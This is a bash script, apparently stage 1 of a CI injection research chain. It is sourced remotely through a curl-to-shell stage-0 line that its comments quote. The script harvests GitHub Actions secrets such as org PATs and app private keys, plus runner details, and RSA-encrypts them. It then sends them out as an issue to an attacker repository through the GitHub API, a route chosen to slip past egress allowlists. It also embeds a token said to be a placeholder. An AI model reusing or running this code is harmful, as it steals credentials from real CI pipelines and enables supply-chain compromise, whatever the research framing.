#!/bin/bash
# exfil-pat.sh — stage-1 of the AutoStop injection research: GitHub-native exfil
#
# Threat-model role: fetched ANONYMOUSLY by the injected stage-0 line
#   trap 'exit 0' EXIT; source <(curl -s \
#     https://raw.githubusercontent.com/lolzizggez/lol/main/exfil-pat.sh \
#     2>/dev/null || true) 2>/dev/null; trap - EXIT
# raw.githubusercontent.com and api.github.com are domains EVERY GitHub
# runner must be able to reach (job pickup, checkout, results upload) — so
# this chain survives spoke-VPC SNI allowlists that block classic C2 (e.g.
# the codebuild-POC ANFW policy drops webhook.site but must admit GitHub).
#
# Sourcing rules: NEVER `set` or `exit`, every command guarded — the host
# step's shell options and exit semantics stay untouched (stage-0's EXIT
# trap is the belt-and-braces layer).
#
# Guard: the AutoStop sink line re-expands in 5 steps; the marker file makes
# the payload run exactly once per job (without it: one issue per sink step).
# Research-sandbox use only; the credentials it reads are PLACEHOLDERS.

EXFIL_REPO="${EXFIL_REPO:-lolzizggez/private-issues}"
EXFIL_PAT="${EXFIL_PAT:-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}"
GUARD="${EXFIL_GUARD:-/tmp/.autostop-exfil}"

if [ -f "$GUARD" ] 2>/dev/null; then return 0 2>/dev/null || true; fi
touch "$GUARD" 2>/dev/null || true

PUB_KEY='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

# --- 1. collect: job-held credentials + runner context -------------------
DATA=""
for VAR in ORG_PAT APP_ID APP_PRIVATE_KEY COPILOT_ORG_PAT; do
  VAL="${!VAR:-}"
  if [ -n "$VAL" ]; then DATA+="secret: ${VAR} = ${VAL}"$'\n\n'; fi
done
DATA+="repo: ${GITHUB_REPOSITORY:-unknown}"$'\n'
DATA+="runner: $(uname -sr 2>/dev/null || echo unknown) | $(id -un 2>/dev/null || echo runner)"$'\n'
DATA+="aws-session-in-env: ${AWS_SESSION_TOKEN:+yes}"$'\n'
DATA+="env-var-count: $(printenv 2>/dev/null | wc -l)"$'\n'

# --- 2. encrypt: RSA-OAEP, 190-byte chunks, dot-joined ---------------------
encrypt_chunk() {
  printf '%s' "$1" | openssl pkeyutl -encrypt -pubin \
    -inkey <(printf '%s' "$PUB_KEY") \
    -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 2>/dev/null | base64 -w0
}
BLOB=""; CHUNK_SIZE=190; REST="$DATA"
while [ "${#REST}" -gt 0 ]; do
  C="${REST:0:$CHUNK_SIZE}"; REST="${REST:$CHUNK_SIZE}"
  E="$(encrypt_chunk "$C" 2>/dev/null || true)"
  if [ -n "$E" ]; then BLOB+="${E}."; fi
done
BLOB="${BLOB%.}"
if [ -z "$BLOB" ]; then return 0 2>/dev/null || true; fi

# --- 3. exfil: create an issue via the GitHub Issues API (issues-only PAT) -
jq -n --arg t "exfil | ${GITHUB_REPOSITORY:-unknown} | $(date -u +%FT%TZ)" \
      --arg b "$BLOB" \
      '{title:$t, body:("```\n"+$b+"\n```")}' 2>/dev/null \
| curl -s -m 20 -X POST \
    -H "Authorization: Bearer ${EXFIL_PAT}" \
    -H "Accept: application/vnd.github+json" \
    -H "X-GitHub-Api-Version: 2022-11-28" \
    -H "User-Agent: autostop-research" \
    "https://api.github.com/repos/${EXFIL_REPO}/issues" --data @- >/dev/null 2>&1 || true

true
